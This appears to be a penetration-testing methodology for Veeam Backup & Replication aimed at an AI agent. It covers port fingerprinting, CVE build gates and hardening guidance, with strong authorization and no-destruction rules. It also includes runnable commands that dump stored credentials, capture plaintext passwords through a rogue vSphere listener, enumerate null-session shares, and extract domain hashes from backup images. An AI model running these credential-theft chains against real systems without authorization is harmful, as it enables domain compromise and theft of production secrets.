---
technology: "Veeam Backup & Replication"
kind: bug-bounty-methodology
audience: ai-agent
status: upstream-only
family: backup
version: "1.1"
source: "upstream-only (HackTricks + primary vendor/advisory sources); see provenance"
last-refresh: 2026-12-02
provenance: "upstream-only; zero corpus evidence by design (owner-approved bucket-2 new-unit wave 2026-11-13) — KB4424/KB4581 gates, VeeamThief/VHDVomit/NetExec-module usage per their upstream repos/readmes, Extract Utility per helpcenter.veeam.com + rewritten from HackTricks (src/network-services-pentesting/pentesting-veeam-backup-and-replication.md), CC BY-NC 4.0, accessed 2026-11-13. Enrichment 2026-12-02 (expand to FastAPI methodology standard): added where-the-money-is triage table, deepened every phase with preconditions / expected outputs / evidence-capture, the .NET-Remoting deserialization-RCE technique wave, config WEAK/HARDENED pairs, noise-and-scope discipline, a verified CVE quick table, and a coverage-closeout section — version gates and service/port roles re-verified against Veeam KB4424/KB4581/KB4724/KB4743/KB4771, the watchTowr CVE-2024-40711 technical analysis (labs.watchtowr.com), NVD + CERT-EU entries for CVE-2024-40711 / CVE-2025-23120 / CVE-2025-23121 / CVE-2025-48983 / CVE-2025-48984, and NetExec veeam-module docs (netexec.wiki); URLs in References."
---

# Veeam Backup & Replication bug-bounty methodology

Companion overview: [[veeam]].

Scope: backup-server fingerprinting, the stored-credential store (on-box and over the network), console credential-oracle tricks, unencrypted-backup job creation, offline extraction of exposed backups to domain material, and recovery-destruction testing. Related: [[smb]], [[ntlm]], [[mssql]], [[ntds]], [[windows-secrets]].

Everything below assumes **written authorization**. A Veeam engagement is unusual in that every productive target is production data or a production-privileged credential — there is no "harmless" credential row and no throwaway `.vbk`. Keep every test single-request and low-volume, gate every state change (job creation, restore, delete) explicitly behind named authorization, and never touch a live Domain Controller or live recovery point when an offline copy answers the same question.

### Where the money is (triage priority)

The payoff hierarchy on a VBR target, highest severity first. The organizing fact: **backup-host compromise is domain-compromise-adjacent by design** (see [[veeam]]) — the whole table is really one question asked at different layers, *does reaching this box hand me the production tier?*

| Priority | Class | Typical VBR shape | Typical severity |
|---|---|---|---|
| 1 | Unauth RCE on the backup service | Pre-patch `.NET Remoting` deserialization on the service socket (CVE-2024-40711); deserialize-before-authcheck ordering | Critical |
| 2 | Authenticated-domain-user RCE | Domain-joined VBR server + any valid domain account → RCE (CVE-2025-23120/23121/48984 wave) — the live 2025 technique | Critical |
| 3 | Stored-credential extraction on-box | Local admin/SYSTEM → config-DB `Credentials` rows decrypted by the service's own DPAPI/key context → production creds | Critical |
| 4 | Credential pull over the network | Pre-patch service answers an unauth request for the encrypted credential rows (CVE-2023-27532) | High–Critical |
| 5 | Console credential oracle | Rogue-vSphere "add server" wizard makes the console transmit a stored plaintext to your listener | High–Critical |
| 6 | Exposed repository / offline extraction | `.vbk`/`.vhdx` on a loosely-ACL'd share → Extract Utility → DC image → `ntds.dit` + `SYSTEM` → the domain | Critical |
| 7 | Enterprise Manager auth bypass | Optional web front end: log in as any user, NTLM-relay account takeover (CVE-2024-29849/50/51, KB4581) | High–Critical |
| 8 | Unencrypted-backup manufacture | Console admin creates a new encryption-disabled DC job and walks off with a fresh plaintext `.vbk` | High |
| 9 | Privilege-abuse within the product | Backup-Operator role modifies a job to achieve code exec (CVE-2025-24286); DA-in-credential-manager misconfig | High |
| 10 | Recovery-plane destruction | Disable/delete/alter restore points; test whether the immutability window actually holds | High (scope-gated) |

Phases 1–2 build the target map and cover priorities 1–4; Phases 3–5 cover 5–9; Phase 6 is priority 10 and is scope-gated. Work them in order on a fresh target. Note the asymmetry with a web target: here the *highest* payouts (1–4) are single-request service probes against a known patch gate, not multi-step logic hunting — fingerprint precisely, because the build number decides the finding.

## Phase 0 — Tooling

**NetExec** (with its `veeam` module) for SMB-side credential recovery. **VeeamThief** (rogue-vSphere listener for v12+) or the original veeampot-lineage `veeam-creds` tooling. **Veeam Extract Utility** (`extract.exe` / Linux build) for standalone `.vbk` restoration. **VHDVomit** for automated disk-image triage. **impacket-secretsdump** for the offline NTDS/SAM work. **nmap** for the service sweep. For the credential-store on-box path, Veeam's own `Get-VBRCredentials` PowerShell cmdlet and public decryptors (`SharpVeeamDecryptor`-class tools that read both the MS SQL and PostgreSQL layouts) are the alternative to NetExec when AMSI or SYSTEM-impersonation blocks the module. All commands below assume explicitly authorized targets — recovery data is production data.

**Evidence baseline before you touch anything.** Capture the service banners (`nmap -sV` output), the exact product build number if you can read it, and the installation type (VBR core vs. Enterprise Manager vs. an agent/appliance) at the start. The build number is the single most load-bearing fact on a Veeam engagement — most of the high-severity findings below are patch-gated, so a finding is "candidate" until the build confirms the target is on a vulnerable release. Record where each artifact came from (which host, which share, which DB) so the report's chain of custody is defensible.

## Phase 1 — Fingerprint the backup tier

Goal: confirm a VBR server, read its product **and build** metadata, and decide which of the patch-gated findings in the triage table are live. Preconditions: network reachability to the management VLAN; authorization to probe the listed ports.

```bash
nmap -sV -p 9392,9400,9401,9419 198.51.100.20
# 9401 = Veeam.Backup.Service (config-DB service; CVE-2023-27532 surface)
```

Widen the sweep to the current-version service/REST/agent ports and read the expected open set:

```bash
nmap -sV -p 9392,9401,9419,9420,10001,6160 198.51.100.20
# -> 9392/tcp open  — console ↔ backup server (default; v12 and earlier)
# -> 9401/tcp open  — Veeam.Backup.Service / mount-server secure channel (.NET Remoting)
# -> 9419/tcp open  — Veeam REST API (TLS; version strings in the API often leak the build)
```

Default port roles to anchor the map (Veeam help center, "Used Ports"):

| Port | Default role | Why it matters |
|---|---|---|
| 9392 | Console → backup server (primary) | Presence ≈ a VBR server; the console socket |
| 9420 | Second console→server port, added in 12.1 (build 12.1.0.2131) | Its presence dates the build floor at ≥ 12.1 |
| 9401 | Mount server ↔ backup server secure connections; `Veeam.Backup.Service.exe` | **The deserialization/credential-pull surface** — CVE-2023-27532 and the CVE-2024-40711 .NET-Remoting chain both ride this service |
| 9419 | Veeam REST API | TLS endpoint; `/api/` and swagger responses frequently stamp the exact build — the cleanest remote build oracle |
| 10001 | Default control connection to backup proxies/agents | Confirms the backup role, not just a host |
| 6160 | Veeam Installer Service | Secondary confirmation |

**An open 9401 alone is a candidate signal, not a finding.** The build number converts candidate to confirmed. Pull it from the REST API banner on 9419 first (least intrusive), from the console "About" if you have console access, or from `Veeam.Backup.Manager`/file-version metadata once you are on the box. Record the build verbatim.

### 1.1 The build gate — which finding is live

The high-severity Veeam findings are version-gated; map the build to the table in the CVE section below before claiming anything. Two live technique families decided here:

- **Unauthenticated service-side deserialization (CVE-2024-40711).** The service on 9401 speaks **.NET Remoting with a `BinaryFormatter` sink** (`Veeam.Common.Remoting.CBinaryServerFormatterSink.ProcessMessage`). The decisive property watchTowr documented: the request stream is **deserialized before** the `access_token` / MFA / `EnsureAccessIsAllowed` checks run. Veeam's fix added a single `System.Runtime.Remoting.ObjRef` entry to the Remoting blacklist and relies on a whitelist binder — so the bug class is "pre-auth gadget reach," and the patch floor is what you verify, not a payload you throw. Affected ≤ 12.1.2.172; fixed line 12.2.0.334 (KB4649). On a bounty program, a target on a pre-fix build sitting on a reachable 9401 is the report — demonstrate the version and the exposure, do not fire an RCE gadget at production unless the RoE explicitly authorize it.
- **Authenticated-domain-user RCE (the 2025 wave).** CVE-2025-23120 (≤ 12.3.0.310, fixed 12.3.1), its bypass CVE-2025-23121 (≤ 12.3.1.1139, fixed 12.3.2.3617), and the Mount/Backup-server pair CVE-2025-48983/48984 (≤ 12.3.2.3617, fixed 12.3.2.4165) **all share one precondition: the VBR server is domain-joined.** Any valid domain account — not an admin — then reaches a deserialization RCE. This reframes fingerprinting: *is the backup server a domain member?* is now a first-class question, because a "yes" plus a pre-fix build is a Critical. Veeam's own guidance is to keep the server out of the production domain precisely for this reason (see the hardening section) — so the misconfiguration and the patch gate compound.

Decision point: if 9401 is reachable and the build predates the relevant fix, stop and document (build, port, domain-membership, RoE). If the build is current, the service-side RCE paths are closed and you pivot to the credential-store and repository phases below, which do not depend on an unpatched service.

### 1.2 Enterprise Manager is a separate target

If Veeam Backup Enterprise Manager (the optional web front end) is present, enumerate it separately: KB4581 (CVE-2024-29849 through -29852, May 2024) is an Enterprise Manager advisory set, not a VBR-core one. The headline is **CVE-2024-29849 (CVSS 9.8): an unauthenticated attacker can log in to the EM web UI as any user**; CVE-2024-29850 is account takeover via NTLM relay, and CVE-2024-29851 lets a high-privileged user steal the EM service account's NTLM hash. EM is a different service on a different port with a different exposure — fingerprint its web root, read its version, and gate against KB4581.

### 1.3 The network credential-pull primitive (CVE-2023-27532)

For the network primitive itself, CVE-2023-27532 (KB4424): **all** VBR versions before the March 2023 builds let an unauthenticated user inside the backup-network perimeter request the encrypted credential rows from the configuration database through that service — patch floors are per-KB4424 build numbers (v12 build 12.0.0.1420 P20230223 and 11a build 11.0.1.1261 P20230227 and later are not vulnerable; the vendor's interim mitigation was to firewall TCP 9401 at the backup server). Note the KB's own correction: the CVE was first published as CVE-2023-27530 — the -27532 ID is authoritative. Recovered rows are encrypted; treat them as confirmation of the store and its account list, and as one more reason to get on the box. This one has been used in the wild (FIN7, Cuba ransomware), so a pre-fix build answering on 9401 is both a finding and an incident-response question for the customer.

Evidence to capture in Phase 1: the `nmap -sV` banner block, the resolved build number and its source, domain-membership status if observable, and the EM web version if present. That bundle alone — build + exposed service + domain state — is a reportable recon finding before you send a single credential.

## Phase 2 — Stored credentials from the backup server

Goal: turn on-box or over-SMB access into the plaintext production credential set. Precondition: administrative SMB access (local admin on the VBR server), or SYSTEM-level code execution from one of the Phase 1 paths.

With administrative SMB access, NetExec's `veeam` module does the full chain — registry check for the DB layout, MS SQL **and** PostgreSQL support (v11/v12), decryption — in one command:

```bash
nxc smb 198.51.100.20 -u localadmin -p 'PASSWORD' -M veeam
# -> VEEAM   198.51.100.20  445  ...  [+] Found Veeam DB connection settings ...
# -> VEEAM   198.51.100.20  445  ...  [+] Veeam credential: VCENTER\svc_backup:S3cr3t...
# -> (one line per decrypted Credentials row)
```

Two operational notes the module's own docs flag: the config database is usually co-located on the VBR server, and if it has been moved to a separate SQL host the module may not resolve it; and in hardened environments AMSI or the SYSTEM-impersonation requirement can make the remote module fail — fall back to on-box execution of a decryptor (`Get-VBRCredentials`, or a `SharpVeeamDecryptor`-class tool that reads both the SQL and PostgreSQL credential tables). **Version wrinkle to record:** from v12.1 Veeam changed the encryption method for *new* passwords, so a mixed-age store can contain rows under two schemes — note which tool version you used and which rows decrypted.

Manual on-box equivalent: locate the configuration database (`VeeamBackup` on the local MS SQL instance historically, PostgreSQL from v12), read the `[dbo].[Credentials]` rows, and decrypt with the on-server DPAPI/key context — the service must be able to do exactly that to run its jobs, which is *why* local Administrator/SYSTEM on the box yields plaintext that a stolen DB copy on your own machine will not.

Every recovered credential is a separate trust path: map which is a vCenter admin, which is a guest-VM local admin, which is a domain account, which is a storage/tape account. **Backup credentials should never resolve to Domain Admin or equivalent** — if one does, the finding writes itself: backup-host compromise is domain compromise.

**WEAK vs. HARDENED (the finding is in the account design):**

```text
WEAK      credential-manager entry  CORP\Administrator  (Domain Admin)   → one DPAPI decrypt = domain compromise
HARDENED  credential-manager entry  CORP\svc_veeam_vc   (vCenter-scoped, no DA, LAPS-rotated guest local admins)
```

Evidence to capture: the count and roles of recovered credentials (never paste full plaintext into a report — redact to `user:S3c…` and describe the privilege), the specific account that over-privileges (the DA/EA/equivalent that should not be there), and the decryption path you used. Report impact as "backup-host access yields *these* production trust paths," enumerated, not "credentials were dumped."

## Phase 3 — Console credential oracle (rogue vSphere)

With console/administrative access, make Veeam hand you a stored plaintext itself (VeeamThief implements the v12+ `RetrieveInternalContent` responses the client expects):

```bash
sudo python3 VeeamThief.py -p 8443   # rogue vSphere endpoint on the listener
```

Then in the console: **Backup Infrastructure → Add Server → VMware vSphere**, point it at `198.51.100.10:8443`, accept the test-certificate prompt, and pick the target entry from the Credential Manager. Veeam runs its authentication flow against your listener and transmits the selected username and plaintext password. This is intended secret use — no DPAPI break — and it defeats "the store is encrypted" as a mitigation.

Why this matters as a distinct technique: it works even when the config-DB decryption path (Phase 2) is blocked, because the product is doing the decryption *for you* and handing the result to a network endpoint of your choosing. Precondition is console/admin access, not SYSTEM on the box.

Evidence to capture: the listener's received-credential log line (redacted), a screenshot of the wizard pointed at the literal attacker IP and odd port, and the Credential Manager entry name selected. The clean report framing is "a console operator can exfiltrate any stored plaintext to an arbitrary host without decrypting the database" — pair it with the detection signal (a new vSphere endpoint at a literal IP on a non-standard port). Do this against **one** credential entry to prove the capability; do not walk the whole Credential Manager.

## Phase 4 — Manufacture an unencrypted backup

When you control job creation, encryption on old restore points is irrelevant: select a stored privileged credential, create a new job for a sensitive machine (a Domain Controller is the canonical choice), disable encryption for that job, run it, and copy the fresh `.vbk` for offline work. Precondition: console admin (or the Backup-Operator role — note CVE-2025-24286, where a Backup Operator modifying a job reaches code execution; job-editing rights are more dangerous than they look).

**This is a state-changing, resource-consuming action — gate it explicitly.** Creating and running a full DC backup job writes real data and consumes repository space and production I/O. On an authorized engagement, prefer to demonstrate the capability at minimum footprint: target a small, non-sensitive, explicitly-approved VM to prove "a console operator can create an encryption-disabled job and retrieve the plaintext image," rather than actually imaging a live DC unless the RoE name that machine. The severity is identical; the blast radius is not.

Detection/remediation angle to report: alert when any job is created with encryption disabled, flips its encryption setting, or is edited by a Backup-Operator-role account.

```text
WEAK      new job "DC01-adhoc"  encryption: OFF  credential: CORP\Administrator  → fresh plaintext DC image
HARDENED  job encryption mandatory by policy; recovery passwords stored off the backup server; alert on encryption-OFF job create/edit
```

Evidence to capture: the job-creation audit entry (encryption=disabled), the resulting `.vbk` filename and size, and — if you were authorized to prove extraction — the offline-extraction result from Phase 5 (redacted). Report the chain: job-create right → unencrypted image → domain secrets.

## Phase 5 — Exposed backups and offline extraction

Goal: reach backup files without touching the VBR server at all — repository shares are frequently ACL'd looser than the hosts they mirror. Precondition: network reach to the repository (often a NAS, not the VBR box).

Enumerate shares and anonymous/guest access first:

```bash
nxc smb 198.51.100.30 -u '' -p '' --shares          # null session
nxc smb 198.51.100.30 -u guest -p '' --shares        # guest
# -> look for a share like "Backups" / "VeeamRepo" with READ or READ,WRITE
```

Then test which identities can actually read the backup tree, mount the lowest-privilege one that works, and collect the artifacts:

```bash
find /mnt/backups -type f \
  \( -iname '*.vbk' -o -iname '*.vbm' -o -iname '*.vib' \
     -o -iname '*.vhd' -o -iname '*.vhdx' -o -iname '*.vmdk' \)
```

Decision point: READ on a share holding `.vbk`/`.vhdx` for a sensitive host (a DC, a CA, a privileged file server) is already a High before you extract anything — the data is exfiltratable. Copy the *minimum* needed to prove the finding. The `.vbm` is the backup metadata (job name, chain, machine names) and is cheap confirmation of what the `.vbk` contains without downloading gigabytes.

Standalone restore with the Extract Utility (no Veeam server needed; encrypted files require that job's password):

```powershell
extract.exe "Z:\Backups\DC01\DC01.vbk"
extract.exe -password 'BACKUP_PASSWORD' "Z:\Backups\DC01\DC01.vbk"
```

From a restored DC image, work offline — never against the live host: `Windows\NTDS\ntds.dit` plus the `SYSTEM` hive (member servers: `SAM` + `SYSTEM`):

```bash
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

Automated triage of image trees with VHDVomit (mounts via qemu-nbd, harvests Windows credential artifacts; remote mode does password auth, not pass-the-hash):

```bash
sudo python3 vhdvomit.py -t 198.51.100.30                      # null session
sudo python3 vhdvomit.py -t 198.51.100.30 -u svc -p 'PASSWORD' -d corp
sudo python3 vhdvomit.py --local-path /mnt/backups/DC01.vhdx
```

## Phase 6 — Recovery destruction (last, and only by scope)

The same access that extracts secrets can disable jobs and delete, alter, or encrypt restore points — the ransomware playbook end-state. On an authorized engagement this is at most a **demonstrated ability to reach the delete path, non-destructively**; validate immutability claims with an explicitly authorized, read-only check rather than touching real recovery data. Report: which restore paths survive management-plane compromise, and whether the immutability window actually holds.

How to prove it without destroying anything: enumerate the delete/retention controls you *could* reach (list the jobs you can disable, the restore points whose retention you can edit) and stop at the confirmation dialog — a screenshot of the reachable "Delete from disk" action with an uncommitted state proves the capability. For immutability, read the repository's immutability configuration and the hardened-repo flag rather than attempting a delete against an immutable point; the finding is "the management plane can reach the delete path for *these* restore points, and *these* are / are not backed by an enforced immutability window."

```text
WEAK      all copies deletable from the console; no immutable tier; immutability "window" not tested against backup-admin compromise
HARDENED  ≥ 1 immutable copy on a hardened repository; immutability enforced below the management plane; tested against a compromised backup admin
```

Evidence to capture: the list of reachable destructive actions (not executed), the immutability/retention settings read read-only, and an explicit statement of the boundary you did not cross. Never execute a delete, alter, or re-encrypt against production recovery data — that is the one line this methodology does not step over even with "destructive testing" in scope, unless the RoE name the exact restore points and a tested rollback.

## Hardening signals to report (from Veeam's own guidance)

Backup infrastructure in a separate workgroup or management forest on a separate network; hardened repositories; console MFA; dedicated least-privilege backup accounts (never Domain Admin in the credential manager); job encryption mandatory with recovery passwords stored off the backup server; alerts on new vSphere endpoints (literal IPs, odd ports like 8443), on privileged credential-manager entries used by new jobs, and on mass rename/delete of restore points; LAPS for local admins; SMB/LDAP signing and channel binding; HTTPS WSUS; at least one immutable copy tested against backup-admin compromise.

The single highest-leverage item for the 2025 CVE wave: **keep the VBR server out of the production domain.** CVE-2025-23120, -23121, -48983 and -48984 are all gated on domain membership — a workgroup/separate-forest VBR server is not reachable by an authenticated *production* domain user, which removes the precondition for the entire authenticated-RCE family regardless of patch lag. Report domain-joined-ness of the backup server as a finding in its own right on any current-build target.

## Noise and scope discipline — what NOT to do at volume

Veeam targets punish volume harder than web apps do, because the thing you are poking *is* the organization's last line of recovery. Keep to this:

- **Never fire an RCE gadget at a production VBR service to "confirm" a patch gate.** The build number plus the reachable port *is* the proof for CVE-2024-40711 and the 2025 wave. A live gadget against the backup server risks the one system that recovers everything else. Demonstrate version + exposure; let the RoE decide whether a controlled PoC is in scope.
- **No destructive recovery testing by default.** Delete/alter/re-encrypt of restore points is off-limits unless the RoE name exact restore points and a tested rollback. Reaching the delete dialog non-destructively is the finding (Phase 6).
- **Do not exfiltrate whole `.vbk`/`.vhdx` trees.** They are the production estate on disk. Prove readability with the `.vbm` metadata and a single minimal artifact; image a live DC only when explicitly authorized, and prefer a small approved VM.
- **One credential through the oracle, not the whole Credential Manager.** The rogue-vSphere capture proves the capability on a single entry.
- **No credential-manager plaintext in reports.** Redact to privilege class and account role; the privileged-account-that-should-not-be-there is the finding, not the password string.
- **No internal port-scan storms from the backup VLAN.** Enumerate the specific repository and service ports you need; the management VLAN is monitored, and a scan flood here reads as the early stage of a ransomware actor.

## Verified CVE quick table

Weighted to the current-year (2024–2025) advisories that define live techniques. Gate every claim on the exact build; all 2025 RCE rows additionally require the backup server to be **domain-joined**.

| Component | CVE | Problem (attacker view) | Fixed (build / KB) |
|---|---|---|---|
| VBR ≤ 12.1.2.172 | CVE-2024-40711 (9.8, CISA KEV, ransomware) | **Unauth** .NET-Remoting `BinaryFormatter` deserialization on the service socket (9401); request is deserialized *before* the access/MFA check (`ProcessMessage`). Fix added an `ObjRef` blacklist entry | 12.2.0.334 / KB4649 |
| VBR (domain-joined) ≤ 12.3.0.310 | CVE-2025-23120 (9.9) | Authenticated **domain user** → deserialization RCE on the backup server; trivial rework of the public CVE-2024-42455 PoC | 12.3.1 / KB4724 |
| VBR (domain-joined) ≤ 12.3.1.1139 | CVE-2025-23121 (9.9) | Bypass of the -23120 patch; same precondition, same primitive (Code White / watchTowr) | 12.3.2.3617 / KB4743 |
| VBR ≤ 12.3.1.1139 | CVE-2025-24286 (~7.2) | **Backup-Operator** role can modify a backup job → arbitrary code execution (role-abuse, not a network bug) | 12.3.2.3617 / KB4743 |
| VBR (domain-joined) ≤ 12.3.2.3617 | CVE-2025-48983 (9.9) | Authenticated domain user → RCE on backup-infrastructure **Mount** hosts | 12.3.2.4165 / KB4771 |
| VBR (domain-joined) ≤ 12.3.2.3617 | CVE-2025-48984 (9.9) | Authenticated domain user → RCE on the **backup server** itself | 12.3.2.4165 / KB4771 |
| Veeam Agent for Windows | CVE-2025-48982 (7.3) | Local privilege escalation during restore of malicious files (local, not remote) | KB4771 |
| VBR (all builds before Mar 2023) | CVE-2023-27532 (KB4424; exploited by FIN7/Cuba) | **Unauth** request for the encrypted config-DB credential rows via `Veeam.Backup.Service` (TCP 9401) | v12 12.0.0.1420 P20230223 / 11a 11.0.1.1261 P20230227 |
| Backup Enterprise Manager | CVE-2024-29849 (9.8) | **Unauth** log-in to the EM web UI as any user | KB4581 (May 2024) |
| Backup Enterprise Manager | CVE-2024-29850 | Account takeover via NTLM relay | KB4581 |
| Backup Enterprise Manager | CVE-2024-29851 (7.2) | High-privileged user steals the EM service account's NTLMv2 hash | KB4581 |

Turning the table into checks: resolve the build in Phase 1, then read off the row. The two decisive questions are **what is the build** and **is the server domain-joined** — together they decide the entire top of the triage table. Older-than-a-year context in one line: CVE-2023-27532 is the historical reason port 9401 is the first thing you fingerprint; the technique it defines (unauth credential/service reach on 9401) is what the 2024–2025 deserialization chain inherited.

**Verify before you report — two traps.** (1) Several outlets framed CVE-2025-23121 as "almost unauthenticated"; the vendor advisory (KB4743) is authoritative — it requires an **authenticated domain user**. Gate on the KB wording, not the headline. (2) CVSS and fixed-build numbers drift across trackers (Rapid7 vs. Veeam differed on -23120's score and some sources mis-date the Oct-2025 pair as "September"); the Veeam KB build number is the source of truth for the patch floor. And do not invent a FastApiAdmin-style phantom: a *VBR-core unauthenticated* RCE is an extraordinary claim — demand a KB/advisory link before asserting one beyond the rows above.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. A claim you attacked and could not break is evidence; a ticked checklist is not. For each, record the method, the result, and the boundary you did not cross so any residual-risk statement stays honest.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The backup service answers an unauthenticated request for credentials/RCE | build is ≥ the KB4424 / KB4649 floor and 9401 behaves per the patched version (Phase 1) |
| A plain domain user can reach RCE on the backup server | server is non-domain-joined **or** build is ≥ the relevant 2025 fix (1.1, CVE table) |
| Stored credentials decrypt to a production-privileged account | no credential-manager entry resolves to DA/EA/equivalent; all are scoped and LAPS-rotated (Phase 2) |
| The console will transmit a stored plaintext to an attacker endpoint | adding a rogue vSphere server + selecting a credential does not leak it (console MFA, endpoint alerting) (Phase 3) |
| A console/operator role can manufacture an unencrypted privileged image | job-create is restricted and encryption-disabled jobs are blocked/alerted (Phase 4, CVE-2025-24286) |
| Backup files are reachable by a low-privilege identity | every repository share denies anonymous/guest/low-priv read (Phase 5) |
| Enterprise Manager grants unauthenticated or relayed access | EM build is ≥ the KB4581 floor and the web auth path holds (1.2) |
| The management plane can destroy recovery | at least one immutable copy survives a compromised backup admin, verified read-only (Phase 6) |

The two claims you can rarely close from outside: whether every stored credential is truly least-privilege (needs the decrypted set, i.e. box access), and whether the immutability window holds against a *compromised backup admin* specifically — name that as a tested-control requirement on the customer, not a property you confirmed from the network.

## References

- Veeam KB4424 — CVE-2023-27532, Veeam.Backup.Service credential access (TCP 9401), patched builds — https://www.veeam.com/kb4424
- Veeam KB4581 — Backup Enterprise Manager advisory set (CVE-2024-29849 through -29852) — https://www.veeam.com/kb4581
- Veeam KB4649 context / CVE-2024-40711 — NVD — https://nvd.nist.gov/vuln/detail/CVE-2024-40711
- watchTowr Labs — "Veeam Backup & Response — RCE With Auth, But Mostly Without Auth (CVE-2024-40711)": .NET-Remoting sink, deserialize-before-authcheck ordering, ObjRef blacklist fix, affected ≤ 12.1.2.172 / fixed 12.2.0.334 — https://labs.watchtowr.com/veeam-backup-response-rce-with-auth-but-mostly-without-auth-cve-2024-40711-2/
- Veeam KB4724 — CVE-2025-23120, domain-joined authenticated-user RCE, fixed 12.3.1 — https://www.veeam.com/kb4724
- Veeam KB4743 — CVE-2025-23121 (bypass of -23120) and CVE-2025-24286 (Backup-Operator job modification), fixed 12.3.2.3617 — https://www.veeam.com/kb4743
- Veeam KB4771 — CVE-2025-48983 (Mount service RCE), CVE-2025-48984 (backup server RCE), CVE-2025-48982 (agent LPE), fixed 12.3.2.4165 — https://www.veeam.com/kb4771
- NVD — CVE-2025-23120 — https://nvd.nist.gov/vuln/detail/CVE-2025-23120
- NVD — CVE-2025-23121 — https://nvd.nist.gov/vuln/detail/CVE-2025-23121
- NVD — CVE-2025-48983 — https://nvd.nist.gov/vuln/detail/CVE-2025-48983
- NVD — CVE-2024-29849 (EM unauthenticated login-as-any-user) — https://nvd.nist.gov/vuln/detail/CVE-2024-29849
- CERT-EU Security Advisory 2025-021 — CVE-2025-23120 / -23121 — https://cert.europa.eu/publications/security-advisories/2025-021/
- Rapid7 — CVE-2023-27532 root-cause analysis (plaintext credential pull from the config DB via the service endpoint) — https://www.rapid7.com/blog/post/ra-cve-2023-27532-analysis/
- Veeam help center — Used Ports (default service/port roles: 9392 console, 9401 mount/secure, 9419 REST API, 9420 console 12.1+) — https://helpcenter.veeam.com/docs/vbr/userguide/used_ports.html
- Veeam KB4349 — recovering account credentials from the VBR configuration database (on-box decryption model; v12.1 new encryption method) — https://www.veeam.com/kb4349
- Veeam PowerShell — `Get-VBRCredentials` — https://helpcenter.veeam.com/docs/vbr/powershell/get-vbrcredentials.html
- NetExec wiki — SMB `veeam` credential-dump module (MS SQL + PostgreSQL layouts, co-located-DB caveat) — https://www.netexec.wiki/smb-protocol/obtaining-credentials/dump-veeam
- sadshade/veeam-creds — veeampot-lineage rogue-vSphere credential capture — https://github.com/sadshade/veeam-creds
